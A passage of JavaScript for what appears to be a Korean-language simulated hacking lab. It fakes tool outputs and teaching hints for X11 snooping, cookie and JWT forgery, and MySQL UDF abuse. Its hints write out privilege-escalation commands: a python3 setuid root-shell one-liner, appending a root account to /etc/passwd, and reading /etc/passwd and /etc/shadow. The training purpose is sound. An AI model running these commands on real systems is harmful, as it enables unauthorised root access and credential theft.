          out(`tshark: reading from '${pcapFile}'...\n\n  1 ${ts}.100  10.66.50.2 → ${M.targetIP}  HTTP  POST /login  user=${M.sshUser}&password=●●●●\n  2 ${ts}.200  ${M.targetIP} → 10.66.50.2  HTTP  200 OK  Set-Cookie: session=abc123\n  3 ${ts}.300  10.66.50.2 → ${M.targetIP}  TCP   SYN  [22/ssh]\n  4 ${ts}.400  ARP  Who has ${M.targetIP}? Tell 10.66.0.1\n\n4 packets` + (filter ? '' : edu('\n\n💡 디스플레이 필터(-Y)로 특정 트래픽만 추출할 수 있어요:\n   -Y "http.cookie"          → 쿠키 포함 HTTP 패킷\n   -Y "http.request.method == POST"  → POST 요청만\n   -Y "ftp.response.arg"     → FTP 응답(비밀번호 포함 가능)\n   -Y "tcp.port == 22"       → SSH 트래픽\n   BurpSuite는 L7 프록시, tshark는 L2~L7 수동 분석 도구예요.')), 'g');
        }
      } else {
        out(`tshark: '${pcapFile}': No such file or directory`, 'e');
      }
    } else {
      addSharkPacket('TCP', '10.66.0.9', M.targetIP, `${sp} → 80 [SYN]`);
      addSharkPacket('TCP', M.targetIP, '10.66.0.9', `80 → ${sp} [SYN, ACK]`);
      addSharkPacket('ARP', '10.66.0.9', '10.66.0.1', `Who has ${M.targetIP}?`);
      addSharkPacket('DNS', '10.66.0.9', '10.66.0.1', 'Standard query A ubuntu-arena');
      const httpReq = `  1 ${ts}.100  10.66.0.9 → ${M.targetIP}  TCP  ${sp} → 80 [SYN]`;
      const httpRes = `  2 ${ts}.150  ${M.targetIP} → 10.66.0.9  TCP  80 → ${sp} [SYN, ACK]`;
      const arp = `  3 ${ts}.200  ARP  Who has ${M.targetIP}? Tell 10.66.0.1`;
      const dns = `  4 ${ts}.250  10.66.0.9 → 10.66.0.1  DNS  Standard query A ubuntu-arena`;
      let lines;
      if (filter && filter.includes('http')) {
        lines = `Capturing on '${iface}'\n\n${httpReq}\n${httpRes}\n\n2 packets captured`;
      } else if (filter && filter.includes('arp')) {
        lines = `Capturing on '${iface}'\n\n${arp}\n\n1 packet captured`;
      } else {
        lines = `Capturing on '${iface}'\n\n${httpReq}\n${httpRes}\n${arp}\n${dns}\n\n4 packets captured`;
      }
      out(lines + edu('\n\n💡 tshark는 Wireshark의 CLI(터미널) 버전이에요.\n   🔇 수동 정찰 — 패킷을 수신만 하므로 IDS에 탐지되지 않아요.\n   📊 tcpdump보다 강력한 디스플레이 필터(-Y)를 지원합니다:\n   -Y "http.cookie"      → 쿠키 추출\n   -Y "ftp.response.arg" → FTP 자격증명 추출\n   -w dump.pcap          → 캡처 저장 후 -r로 오프라인 분석'), 'g');
    }
  }
  else if (c === 'wireshark') {
    out(`Wireshark GUI를 열었습니다.` + edu('\n\n💡 Wireshark = GUI 패킷 분석기\n   디스플레이 필터로 특정 트래픽만 볼 수 있어요:\n   http.cookie / ftp / tcp.port == 22 / arp\n   tshark 명령으로도 동일한 분석이 가능합니다.'), 'g');
    openWin('winShark'); renderShark();
  }
  // ── X11 공격 체인 ──
  else if (c === 'xwd') {
    const dm = arg.match(/-display\s+(\S+)/), om = arg.match(/-out\s+(\S+)/);
    if (!dm) return out('xwd: 사용법 — xwd -root -screen -silent -display <대상>:0 -out <파일>\n  예: xwd -root -screen -silent -display ubuntu-arena:0 -out screenshot.xwd', 'e');
    const display = dm[1], host = display.split(':')[0];
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`xwd: unable to open display "${display}"`, 'e');
    if (!M.x11Open) return out(`xwd: unable to open display "${display}" — Connection refused` + edu(`\n\n💡 X11 접근이 거부되었습니다.\n   먼저 nmap --script=x11-access -p 6000 ${host} 로 X11 접근 가능 여부를 확인하세요.`), 'w');
    const fname = om ? om[1] : 'screenshot.xwd';
    M.x11Captured = fname;
    out(`xwd: getting image from display ${display}\nxwd: window name: "root" (root window)\nxwd: image saved → ${fname} (1920×1080, 24-bit depth, 6.2MB)` + edu('\n\n💡 xwd(X Window Dump)는 X 서버의 화면을 캡처하는 도구예요.\n   -root: 전체 화면 캡처  -screen: 화면 전체  -silent: 경고 없이\n   캡처한 .xwd 파일은 convert로 jpg/png 변환 후 feh로 볼 수 있어요.\n   ⚠ Morris Worm(1988)도 X11 취약점을 이용했어요!'), 'g');
  }
  else if (c === 'xdotool') {
    if (!rest[0] || rest[0] !== 'key') return out('xdotool: 사용법 — DISPLAY=<대상>:0 xdotool key <키입력...>\n  예: DISPLAY=ubuntu-arena:0 xdotool key alt+Tab c a t space slash e t c slash p a s s w d KP_Enter', 'e');
    if (!M.x11Open) return out('xdotool: cannot open display — X11 접근 권한 없음' + edu('\n\n💡 먼저 nmap --script=x11-access로 X11 접근을 확인하세요.'), 'w');
    const keys = rest.slice(1);
    if (!keys.length) return out('xdotool: key 뒤에 보낼 키입력을 적어주세요.\n  예: xdotool key c a t space slash e t c slash p a s s w d KP_Enter', 'e');
    const keyMap = { space: ' ', slash: '/', KP_Enter: '↵', Return: '↵', BackSpace: '⌫', Tab: '⇥', Escape: 'Esc' };
    const keyStr = keys.map(k => keyMap[k] || (k.includes('+') ? `[${k}]` : k)).join('');
    M.x11KeysSent = (M.x11KeysSent || '') + keyStr + '\n';
    M.x11Captured = null; M.x11Converted = null;
    out(`xdotool: sending ${keys.length} key events to ${M.targetIP}:0\n  → ${keyStr}` + edu('\n\n💡 xdotool은 X11 서버에 가상 키입력/마우스 이벤트를 보내는 도구예요.\n   DISPLAY=<대상>:0 환경변수로 대상 디스플레이를 지정합니다.\n   타겟 화면에서 명령이 실행되었어요!\n   결과 확인: xwd → convert → feh 순서로 화면을 다시 캡처하세요.\n\n   🗡️ 응용: cat /etc/passwd 입력 후 캡처 → 사용자 목록 획득\n   🛡️ 대책: xhost - (접근 제한), X11 대신 Wayland 사용'), 'g');
  }
  else if (c === 'xev') {
    if (!M.x11Open) return out('xev: unable to open display — X11 접근 권한 없음' + edu('\n\n💡 먼저 nmap --script=x11-access로 X11 접근을 확인하세요.'), 'w');
    const user = M.sshUser || 'ops';
    const ts = new Date().toTimeString().slice(0, 8);
    out(`xev: monitoring X11 events on ${M.targetIP}:0 ...\n\nKeyPress event, serial 28, synthetic NO, window 0x3200001\n  state 0x0, keycode 38 (keysym 0x61, a), same_screen YES\nKeyRelease event, serial 28, synthetic NO, window 0x3200001\n  state 0x0, keycode 38 (keysym 0x61, a)\nKeyPress event, serial 28, synthetic NO, window 0x3200001\n  state 0x0, keycode 56 (keysym 0x62, b), same_screen YES\nMotionNotify event, serial 28, synthetic NO, window 0x3200001\n  root 0x1e3, event 0x3200001, (340,220), root:(345,248)\nButtonPress event, serial 28, synthetic NO, window 0x3200001\n  button 1, state 0x0, (340,220)\nFocusIn event, serial 29, synthetic NO, window 0x3200001\n  mode NotifyNormal, detail NotifyPointer\n... (Ctrl+C 로 종료)` + edu('\n\n💡 xev(X Event viewer)는 X 서버의 모든 이벤트를 모니터링하는 도구예요.\n   키 입력(KeyPress/Release), 마우스 이동, 클릭, 포커스 변경 등\n   모든 이벤트를 실시간으로 볼 수 있어요.\n\n   🗡️ 공격: DISPLAY=<타겟>:0 xev → 원격 키로거로 활용!\n       키코드(keycode) + keysym으로 타겟이 입력하는 비밀번호 추출 가능\n   🛡️ 방어: xhost -로 외부 접근 차단, MIT-MAGIC-COOKIE 인증 사용'), 'g');
  }
  else if (c === 'xspy') {
    if (!M.x11Open) return out('xspy: cannot attach to display — X11 접근 권한 없음' + edu('\n\n💡 먼저 nmap --script=x11-access로 X11 접근을 확인하세요.'), 'w');
    const user = M.sshUser || 'ops';
    const fakeTyped = [`su root`, `${M.sshPw || 'arena-Backup-2026'}`, `cat /etc/shadow`, `ssh admin@10.66.10.5`];
    const lines = fakeTyped.map((txt, i) => {
      const delay = (1.2 + i * 2.3).toFixed(1);
      return `[+${delay}s] ${txt}`;
    }).join('\n');
    out(`xspy: sniffing keystrokes on ${M.targetIP}:0 ...\n\n${lines}\n[+12.4s] (idle — waiting for input)\n... (Ctrl+C 로 종료)` + edu('\n\n💡 xspy는 X11 전용 키스트로크 스니퍼예요.\n   xev와 달리 키 입력만 추출해서 읽기 쉽게 출력합니다.\n   타겟이 타이핑하는 비밀번호·명령어가 실시간으로 노출돼요!\n\n   🗡️ 위험: 패스워드, SSH 명령어 등 모든 키 입력이 평문으로 캡처됨\n   🛡️ 대책: xhost - (필수), X11 → Wayland 전환, XSecurity 확장 활성화\n   📌 xspy는 비밀번호를 입력하는 순간 가장 위험 — su, sudo, ssh 등'), 'g');
    M.x11Spied = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'convert') {
    const parts = arg.split(/\s+/).filter(Boolean);
    if (parts.length < 2) return out('convert: 사용법 — convert <입력파일> <출력파일>\n  예: convert screenshot.xwd screenshot.jpg', 'e');
    const src = parts[0], dst = parts[parts.length - 1];
    if (!M.x11Captured || src !== M.x11Captured) return out(`convert: unable to open image '${src}': No such file or directory` + edu('\n\n💡 먼저 xwd로 화면을 캡처하세요.'), 'e');
    M.x11Converted = dst;
    const isJpg = dst.endsWith('.jpg') || dst.endsWith('.jpeg');
    out(`convert: ${src} → ${dst} (1920×1080, ${isJpg ? '6.2MB → 480KB JPEG' : '6.2MB → 2.1MB PNG'})` + edu(`\n\n💡 ImageMagick의 convert로 xwd → jpg/png 변환이 가능해요.\n   Kali Linux에는 imagemagick이 기본 설치되어 있습니다.\n   변환 후 feh ${dst} 로 이미지를 확인하세요.`), 'g');
  }
  else if (c === 'feh') {
    const fname = arg.trim();
    if (!fname) return out('feh: 사용법 — feh <이미지파일>\n  예: feh screenshot.jpg', 'e');
    if (!M.x11Converted || fname !== M.x11Converted) {
      if (M.x11Captured && fname === M.x11Captured) return out(`feh: '${fname}' — xwd 형식은 직접 볼 수 없어요.` + edu(`\n💡 먼저 convert ${fname} screenshot.jpg 로 변환하세요.`), 'w');
      return out(`feh: '${fname}': No such file or directory`, 'e');
    }
    const user = M.sshUser || 'ops';
    const hasKeySent = M.x11KeysSent;
    const dataUrl = drawFehScreen(user, hasKeySent);
    const eduMsg = edu(`\n\n💡 타겟의 현재 화면을 캡처했습니다!\n   ${hasKeySent ? 'xdotool로 보낸 명령의 실행 결과가 보여요.' : '터미널·브라우저·파일 관리자가 보이네요.'}\n   xdotool로 명령을 보내고 다시 캡처하면 그 결과도 볼 수 있어요.`);
    const o = byId('tout');
    const caption = `  📐 1920×1080  24-bit  |  ${hasKeySent ? 'xdotool 명령 실행 후 재캡처' : '초기 화면'}`;
    o.insertAdjacentHTML('beforeend', line(esc(`feh: displaying ${fname} (1920×1080)`), 'g')
      + `<img src="${dataUrl}" alt="X11 screen capture" style="display:block;width:100%;max-width:480px;border-radius:6px;margin:4px 0 6px;border:1px solid #414868;cursor:zoom-in" onclick="this.style.maxWidth=this.style.maxWidth==='480px'?'100%':'480px'">\n`
      + line(esc(caption), 'g') + (eduMsg ? line(esc(eduMsg.slice(2)), 'g') : ''));
    o.scrollTop = o.scrollHeight;
  }
  else if (c === 'apt') {
    const instM = arg.match(/install\s+(.+)/);
    if (!instM) return out('apt: 사용법 — apt install <패키지>\n  예: apt -y install imagemagick', 'e');
    const pkgs = instM[1].trim();
    out(`Reading package lists... Done\nBuilding dependency tree... Done\n${pkgs.split(/\s+/).map(p => `${p} is already the newest version.`).join('\n')}\n0 upgraded, 0 newly installed, 0 to remove.` + edu('\n\n💡 Kali Linux에는 보안 테스트에 필요한 도구가 대부분 사전 설치되어 있어요.\n   imagemagick(convert), feh, xdotool 등이 포함되어 있습니다.'), 'g');
  }
  // ── 시스템 정보 ──
  else if (c === 'uname') out('Linux kali 6.1.0-kali9-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux');
  else if (c === 'ifconfig' || (c === 'ip' && rest[0] === 'addr')) out('eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.66.0.9  netmask 255.255.0.0  broadcast 10.66.255.255\n        ether 02:42:0a:42:00:09  txqueuelen 1000  (Ethernet)');
  else if (c === 'ip' && rest[0] === 'route') out('default via 10.66.0.1 dev eth0\n10.66.0.0/16 dev eth0 proto kernel scope link src 10.66.0.9');
  else if (c === 'export') out(arg ? '' : 'TERM=xterm-256color\nSHELL=/bin/bash\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\nHOME=/home/kali\nLOGNAME=kali');
  else if (c === 'echo') out(arg);
  // ── BurpSuite 쿠키 변조 체인 ──
  else if (c === 'burpsuite') {
    if (M.attackPath !== 'cookie_hijack') return out('burpsuite: 이 경로에서는 BurpSuite가 필요하지 않습니다.', 'w');
    if (M.burpActive) { openWin('winBurp'); renderBurp(); return out('BurpSuite가 이미 실행 중입니다. GUI 창을 열었어요.', 'w'); }
    M.burpActive = true;
    out(`BurpSuite Community Edition v2024.8.1\n────────────────────────────────────\n[*] Proxy listener: 127.0.0.1:8080\n[*] Intercept is OFF\n\n프록시 가동 완료. BurpSuite GUI 창이 열립니다.` + edu('\n\n💡 BurpSuite는 HTTP 프록시 도구예요.\n   브라우저와 웹 서버 사이에 끼어들어 요청·응답을 가로채고 수정할 수 있어요.\n   🗡️ 공격: 쿠키·헤더·파라미터를 실시간으로 조작해 인증 우회·권한 상승\n   🛡️ 방어: HTTPS 강제, Secure+HttpOnly 쿠키, 서버 측 세션 검증'), 'g');
    openWin('winBurp'); renderBurp();
  }
  else if (c === 'intercept') {
    if (!M.burpActive) return out('intercept: BurpSuite가 실행되지 않았습니다. 먼저 burpsuite 를 실행하세요.', 'e');
    const sub = (rest[0] || '').toLowerCase();
    if (sub === 'on') {
      M.interceptOn = true;
      out('[Proxy] Intercept is ON — 다음 HTTP 요청이 가로채집니다.\ncurl 로 로그인 요청을 보내면 가로챈 요청을 볼 수 있어요.' + edu('\n\n💡 Intercept ON 상태에서 브라우저가 보내는 모든 HTTP 요청이 BurpSuite에서 멈춰요.\n   요청 내용(쿠키, 헤더, 파라미터)을 확인하고 수정한 뒤 Forward로 전달합니다.'), 'g');
    } else if (sub === 'off') {
      M.interceptOn = false; M.interceptedReq = null;
      out('[Proxy] Intercept is OFF — 요청이 자동 통과됩니다.', 'g');
    } else {
      return out('intercept: 사용법 — intercept on 또는 intercept off', 'e');
    }
    renderBurp();
  }
  else if (c === 'cookie') {
    if (!M.burpActive) return out('cookie: BurpSuite가 실행되지 않았습니다. 먼저 burpsuite 를 실행하세요.', 'e');
    const sub = (rest[0] || '').toLowerCase();
    if (sub === 'show') {
      if (!M.interceptedReq) return out('[Cookie Jar] 가로챈 요청이 없습니다.\nintercept on 상태에서 curl 로 로그인 요청을 먼저 보내세요.', 'w');
      const entries = Object.entries(M.cookieJar).map(([k, v]) => `  ${k}=${v}`).join('\n');
      out(`[Cookie Jar] 현재 쿠키:\n${entries}` + edu('\n\n💡 서버가 Set-Cookie로 보낸 쿠키가 프록시에 캡처되었어요.\n   role=user를 role=admin으로 바꾸면 권한이 상승될 수 있어요!\n   cookie set role=admin 으로 쿠키를 변조하세요.'), 'g');
    } else if (sub === 'set') {
      if (!M.interceptedReq) return out('[Cookie] 가로챈 요청이 없습니다. intercept on 상태에서 로그인 요청을 먼저 보내세요.', 'w');
      const kv = rest.slice(1).join(' ').match(/^(\S+?)=(.+)$/);
      if (!kv) return out('cookie set: 사용법 — cookie set <key>=<value>\n  예: cookie set role=admin', 'e');
      const key = kv[1], val = kv[2];
      const oldVal = M.cookieJar[key];
      M.cookieJar[key] = val;
      out(`[Cookie 변조] ${key}: ${oldVal || '(없음)'} → ${val}` + (key === 'role' && val === 'admin' ? edu('\n\n💡 role=admin으로 변조 완료!\n   이제 forward 명령으로 변조된 요청을 서버로 전달하세요.\n   서버가 쿠키를 신뢰하면 관리자 권한으로 접근할 수 있어요.\n   🛡️ 방어: 역할 정보는 쿠키가 아닌 서버 측 세션에 저장해야 합니다.') : ''), 'g');
    } else {
      return out('cookie: 사용법 — cookie show | cookie set <key>=<value>', 'e');
    }
    renderBurp();
  }
  else if (c === 'forward') {
    if (!M.burpActive) return out('forward: BurpSuite가 실행되지 않았습니다.', 'e');
    if (!M.interceptedReq) return out('[Forward] 가로챈 요청이 없습니다.\nintercept on 후 curl 로 로그인 요청을 보내세요.', 'w');
    forwardReq();
  }
  else if (c === 'firefox' || c === 'browser') {
    const start = (arg || '').trim().replace(/^['"]|['"]$/g, '') || 'http://www.ubuntu-arena.com/';
    out(`Firefox ESR 를 실행합니다 — ${start}\n[*] 페이지를 둘러보고 "소스 보기"로 숨은 단서(주석·hidden 필드·API 경로)를 확인하세요.`, 'g');
    openWin('winBrowser'); brNavigate(start);
  }
  else if (c === 'zap') {
    out(`OWASP ZAP 2.17.1 by Checkmarx\n──────────────────────────────\n[*] Main Proxy: 127.0.0.1:8080\n[*] ZAP GUI를 열었습니다.` + edu('\n\n💡 OWASP ZAP = 오픈소스 웹 취약점 스캐너\n   Quick Start에서 URL을 입력하고 Attack을 누르면\n   Spider(크롤링) + Active Scan(취약점 탐지)이 자동 실행돼요.\n   🗡️ 공격: 웹 앱의 알려진 취약점(XSS, SQLi, CSRF 등)을 자동 탐지\n   🛡️ 방어: 보안 헤더 설정, 입력값 검증, WAF 도입'), 'g');
    openWin('winZap'); renderZap();
  }
  else if (c === 'skipfish') {
    let t = arg.replace(/^(-\S+\s+)*/, '').replace(/^-o\s+\S+\s+/, '').trim();
    if (!t) { out('skipfish: 사용법 — skipfish -o <출력디렉터리> <URL>\n  예: skipfish -o skipfish_res http://ubuntu-arena/', 'e'); return; }
    t = t.replace(/^https?:\/\//, '').replace(/\/+$/, '');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) { out(`skipfish: ${t} — 대상에 연결할 수 없습니다`, 'e'); return; }
    out(`skipfish version 2.10b by lcamtu@google.com\n- ${M.targetIP} -\n[*] Scan started. GUI에서 실시간 진행 상황을 확인하세요.` + edu('\n\n💡 Skipfish = Google이 만든 오픈소스 웹 보안 스캐너\n   빠른 크롤링 + OWASP Top 10 취약점 자동 탐지.\n   HTML 보고서로 결과를 출력합니다.\n   🗡️ 공격: SQLi, XSS, 디렉터리 순회 등 자동 탐지\n   🛡️ 방어: WAF 도입, 보안 헤더, 입력값 검증'), 'g');
    openWin('winSkip');
    if (!M.sfScanning && !M.sfDone) sfStartScan();
  }
  else if (c === 'msfconsole') {
    out('Metasploit Framework 콘솔을 엽니다...' + edu('\n\n💡 Metasploit = 세계에서 가장 많이 쓰이는 모의침투 프레임워크\n   exploit 모듈 + payload 조합으로 취약점을 실제 공격합니다.\n   🗡️ 공격: search, use, set, exploit 명령으로 공격 수행\n   🛡️ 방어: 패치 적용, IDS/IPS, 최소 권한 원칙'), 'g');
    openWin('winMsf'); msfInit();
  }
  else if (c === 'jwt-crack' || c === 'jwt_tool') {
    if (!arg) return out(`${c}: 사용법 — ${c} <JWT토큰>`, 'e');
    if (M.jwtData) {
      const jd = M.jwtData;
      const parts = arg.trim().split('.');
      if (parts.length !== 3) return out(`${c}: 유효한 JWT 형식이 아닙니다 (header.payload.signature)`, 'e');
      out(`[*] JWT Cracker v1.0\n[*] Algorithm: HS256\n[*] Testing common secrets...\n[+] Trying: secret        ... FAIL\n[+] Trying: password       ... FAIL\n[+] Trying: ${jd.secret}  ... SUCCESS!\n\n[+] Secret found: ${jd.secret}\n\n[*] Decoded header:  {"alg":"HS256","typ":"JWT"}\n[*] Decoded payload: ${atob(parts[1] + '==')}\n\n[+] 비밀키를 알았으니 role:admin 으로 JWT를 위조하세요!` + edu(`\n\n💡 JWT 비밀키 크래킹!\n   약한 비밀키(${jd.secret})를 사전 공격으로 찾았어요.\n   위조 방법: 페이로드의 role을 "admin"으로 바꾸고\n   찾은 비밀키로 다시 서명해 /api/admin에 보내세요.\n   대책: 256비트+ 랜덤 키, RS256 비대칭 서명 사용.`), 'g');
      M.jwtSecretCracked = true;
    } else {
      out(`[*] JWT Cracker v1.0\n[-] JWT 토큰이 이 시나리오에서는 사용되지 않습니다.`, 'w');
    }
  }
  else if (c === 'getcap') {
    if (!M.pivot) return out('getcap: 명령을 찾을 수 없습니다. 외부 단계에서는 사용할 수 없어요.', 'e');
    const target = arg.replace(/-r\s*/, '').trim() || '/';
    if (M.def.capData || (M.def.sol && M.def.sol.flaw === 'cap_abuse')) {
      const capBin = M.def.capData ? M.def.capData.binary : '/usr/bin/python3';
      const capName = M.def.capData ? M.def.capData.cap : 'cap_setuid';
      out(`${capBin} = ${capName}+ep` + edu(`\n\n💡 Linux Capabilities!\n   ${capBin} 에 ${capName} capability가 설정되어 있어요.\n   이 capability로 UID를 0(root)으로 변경할 수 있습니다.\n   ${capBin === '/usr/bin/python3' ? 'python3 -c "import os; os.setuid(0); os.system(\'/bin/bash\')"' : capBin + ' 을 이용해 root 셸을 획득하세요.'}`), 'g');
    } else {
      out(`${target}: 특별한 capability가 발견되지 않았습니다.`, 'w');
    }
  }
  else if (c === 'openssl') {
    if (!M.pivot) return out('openssl: 명령을 찾을 수 없습니다.', 'e');
    if (arg.startsWith('passwd')) {
      const passArg = arg.match(/-1\s+-salt\s+(\S+)\s+(\S+)/);
      if (passArg) {
        const salt = passArg[1], pw = passArg[2];
        const fakeHash = '$1$' + salt + '$' + Array.from({ length: 22 }, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789./'.charAt(Math.floor(Math.random() * 64))).join('');
        M._genHash = fakeHash;
        out(fakeHash + edu(`\n\n💡 MD5 해시를 생성했어요!\n   이 해시를 /etc/passwd에 넣으면 root 비밀번호를 직접 설정할 수 있어요.\n   echo 'hacker:${fakeHash}:0:0::/root:/bin/bash' >> /etc/passwd\n   그리고 su hacker 로 root 셸을 획득하세요.`), 'g');
      } else {
        out('openssl: 사용법 — openssl passwd -1 -salt <salt> <password>', 'e');
      }
    } else {
      out('openssl: 하위 명령을 적어주세요 (예: openssl passwd -1 -salt xyz pass123)', 'e');
    }
  }
  else out(`${c}: 명령을 찾을 수 없습니다. help 를 보세요.`, 'e');
}
function exec(cmd) {
  const envM = cmd.match(/^([A-Z_]+=\S+\s+)+(.+)$/);
  if (envM) { const realCmd = envM[2]; const envStr = cmd.slice(0, cmd.indexOf(realCmd)).trim(); M._envVars = envStr; cmd = realCmd; }
  else { M._envVars = null; }
  const [c0, ...rest] = cmd.split(/\s+/); const arg = rest.join(' '), c = c0.replace(/^\/(usr\/(local\/)?)?bin\//, '');
  const out = (s, cls) => tprint(s, cls);
  if (rest.includes('--help') || (rest.length === 1 && rest[0] === '-h')) { const h = CMD_HELP[c]; if (h) { out(h, 'g'); return; } }
  if (M.mysqlMode) {
    const mc = cmd.trim(), mcl = mc.toLowerCase().replace(/;\s*$/, '');
    if (mcl === 'quit' || mcl === 'exit') { M.mysqlMode = false; out('Bye', 'g'); setPrompt(); return; }
    if (mcl === 'show grants' || mcl === 'show grants for current_user()') {
      out(`+---------------------------------------------------+\n| Grants for root@localhost                         |\n+---------------------------------------------------+\n| GRANT ALL PRIVILEGES ON *.* TO 'root'@'localhost' |\n| WITH GRANT OPTION                                 |\n+---------------------------------------------------+` + edu('\n\n💡 ALL PRIVILEGES = DBA 최고 권한.\n   FILE 권한으로 파일시스템에 접근하고,\n   INSERT 권한으로 UDF를 plugin_dir에 생성할 수 있어요.'), 'g'); return;
    }
    if (mcl === 'show databases') {
      const dbName = M.def.org ? M.def.org.replace(/\s/g, '_').toLowerCase() + '_db' : 'app_db';
      out(`+--------------------+\n| Database           |\n+--------------------+\n| information_schema |\n| ${dbName.padEnd(18)} |\n| mysql              |\n| performance_schema |\n+--------------------+`, 'g'); return;
    }
    if (mcl.startsWith('use ')) { out(`Database changed`, 'g'); return; }
    if (mcl === 'show tables') { out(`+----------------+\n| Tables_in_db   |\n+----------------+\n| users          |\n| sessions       |\n| config         |\n+----------------+`, 'g'); return; }
    if (mcl.includes('select') && mcl.includes('from') && mcl.includes('user')) {
      out(`+----+----------+-------------------+\n| id | username | password          |\n+----+----------+-------------------+\n|  1 | admin    | admin_secure!2024 |\n|  2 | app      | app_readonly_pw   |\n+----+----------+-------------------+`, 'g'); return;
    }
    if (mcl.includes('show variables') && mcl.includes('plugin_dir')) {
      out(`+---------------+------------------------+\n| Variable_name | Value                  |\n+---------------+------------------------+\n| plugin_dir    | /usr/lib/mysql/plugin/ |\n+---------------+------------------------+`, 'g'); return;
    }
    if (mcl.includes('create function') && mcl.includes('sys_exec')) {
      out(`Query OK, 0 rows affected` + edu('\n\n💡 UDF(User Defined Function) 생성 완료!\n   sys_exec()로 MySQL 프로세스(root) 권한으로 OS 명령을 실행할 수 있어요.\n   DB 침투 8단계 중 7단계(UDF로 임의 코드 실행)에 해당해요.\n   대책: plugin_dir 쓰기 권한 제거, DB 계정 최소 권한.'), 'g');
      M.udfLoaded = true; return;
    }
    if (mcl.includes('sys_exec') && M.udfLoaded) {
      const cmdMatch = mc.match(/sys_exec\s*\(\s*['"](.+?)['"]\s*\)/i);
      if (cmdMatch) {
        const osCmd = cmdMatch[1];
        if (osCmd.includes('chmod') && osCmd.includes('/root/flag.txt')) {
          const fn = resolve('/root/flag.txt');
          if (fn) { fn.read = 'all'; }
          out(`+---------------------------+\n| sys_exec('${osCmd}') |\n+---------------------------+\n|                         0 |\n+---------------------------+` + edu('\n\n💡 sys_exec()로 OS 명령 실행 성공!\n   MySQL이 root로 실행 중이라 chmod가 root 권한으로 적용됐어요.\n   DB 침투 8단계 중 8단계(호스트 권한 상승)에 해당해요.\n   이제 exit로 mysql을 나간 뒤 cat /root/flag.txt 로 플래그를 읽으세요.'), 'g');
          const flawGoal = M.def.extPhase ? 3 : 2;
          if (M.goal <= flawGoal) redGoal(flawGoal);
        } else if (osCmd.includes('chmod') && osCmd.includes('/etc/shadow')) {
          out(`+---------------------------+\n| sys_exec('${osCmd}') |\n+---------------------------+\n|                         0 |\n+---------------------------+`, 'g');
        } else {
          out(`+------------------+\n| sys_exec('${osCmd}') |\n+------------------+\n|                0 |\n+------------------+`, 'g');
        }
      } else { out('ERROR 1305 (42000): FUNCTION sys_exec does not exist', 'e'); }
      return;
    }
    if (mcl.includes('sys_exec') && !M.udfLoaded) { out('ERROR 1305 (42000): FUNCTION sys_exec does not exist' + edu('\n\n💡 sys_exec UDF가 아직 생성되지 않았어요.\n   CREATE FUNCTION sys_exec RETURNS INTEGER SONAME \'lib_mysqludf_sys.so\'; 로 먼저 생성하세요.'), 'e'); return; }
    if (mcl.includes('select')) { out('+-------+\n| 1     |\n+-------+', 'g'); return; }
    out('ERROR 1064 (42000): You have an error in your SQL syntax', 'e'); return;
  }
  if (c === 'help') out('둘러보기: ls [-la] · cd <dir> · pwd · cat <file> · grep <글자> <file> · find <dir> [-perm -4000]\n내 정보 : whoami · id · groups · history · clear\n시스템  : ps aux · env · uname -a · hostname · df -h · mount · last · w\n파일    : stat <file> · file <file> · strings <file> · base64 <file> · getfacl <file>\n만들기  : touch <file> · mkdir <dir> · echo 글 > <file> · rm [-r] <내가 만든 것>\n권한    : su <user> · sudo -l · sudo <명령> · exit\n스케줄  : crontab -l\n컨테이너: docker ps · docker run -v /host:/mnt alpine cat /mnt/<file>\nDB      : mysql -u <user> -p<비밀번호>  (MySQL 접속)\n스캐너  : linpeas · linenum\n셸      : 파이프 「cat /etc/passwd | grep -v nologin | cut -d: -f1」 · 변수 「U=$(whoami)」→ $U · 반복 「for u in root deploy; do id $u; done」\n편의    : Tab 자동완성 · ↑↓ 지난 명령 · Ctrl+L 지우기\n목표: 관리자 자격증명을 찾아 권한을 올리고 /root/flag.txt(보석)를 여세요.', 'g');
  else if (c === 'clear') byId('tout').innerHTML = '';
  else if (c === 'pwd') out(M.pwd);
  else if (c === 'whoami') out(M.user);
  else if (c === 'id') { const u = M.user, uid = u === 'root' ? 0 : 1000, dk = M.def.users[u] && M.def.users[u].docker, ck = M.def.users[u] && M.def.users[u].cron; const grps = []; if (dk) grps.push('999(docker)'); if (ck) grps.push('16(cron)'); out(`uid=${uid}(${u}) gid=${uid}(${u})` + (grps.length ? ' groups=' + uid + '(' + u + '),' + grps.join(',') : '')); }
  else if (c === 'history') out(M.hist.map((h, i) => `  ${i + 1}  ${h}`).join('\n'));
  else if (c === 'ls') { const p = abspath(rest.find(x => !x.startsWith('-')) || '.'); const n = resolve(p); if (!n) out(`ls: ${p}: 그런 파일이나 디렉터리가 없습니다`, 'e'); else if (n.t === 'f') out(p.split('/').pop()); else { const fl = rest.filter(x => x.startsWith('-')).join(''); const la = fl.includes('a'); const names = Object.keys(n.children || {}).filter(nm => la || !nm.startsWith('.')); out(fl.includes('l') ? names.map(nm => { const ch = n.children[nm]; const perm = ch.t === 'd' ? 'drwxr-xr-x' : ch.suid ? '-rwsr-xr-x' : ch.writable ? '-rwxrwxrwx' : '-rw-r--r--'; return `${perm} ${ch.own || 'root'}\t${nm}`; }).join('\n') : (names.join('  ') || '')); } }
  else if (c === 'cd') { const p = abspath(arg || '~'); const n = resolve(p); if (!n) out(`cd: ${arg}: 그런 디렉터리가 없습니다`, 'e'); else if (n.t !== 'd') out(`cd: ${arg}: 디렉터리가 아닙니다`, 'e'); else { M.pwd = p; setPrompt(); if (!byId('winFiles').hidden) { byId('fview').hidden = true; renderFiles(M.pwd); } } }
  else if (c === 'cat') { if (!arg) return out('cat: 읽을 파일을 적어주세요 (예: cat notes.txt)', 'e'); const p = abspath(arg); const n = resolve(p); if (!n) out(`cat: ${arg}: 그런 파일이 없습니다`, 'e'); else if (n.t !== 'f') out(`cat: ${arg}: 디렉터리입니다 — ls 로 안을 보세요`, 'e'); else if (!canRead(n)) { out(`cat: ${arg}: 허가 거부 (permission denied) — 지금은 ${M.user}`, 'e'); noise(4); } else { out(n.content); onRead(p, n); } }
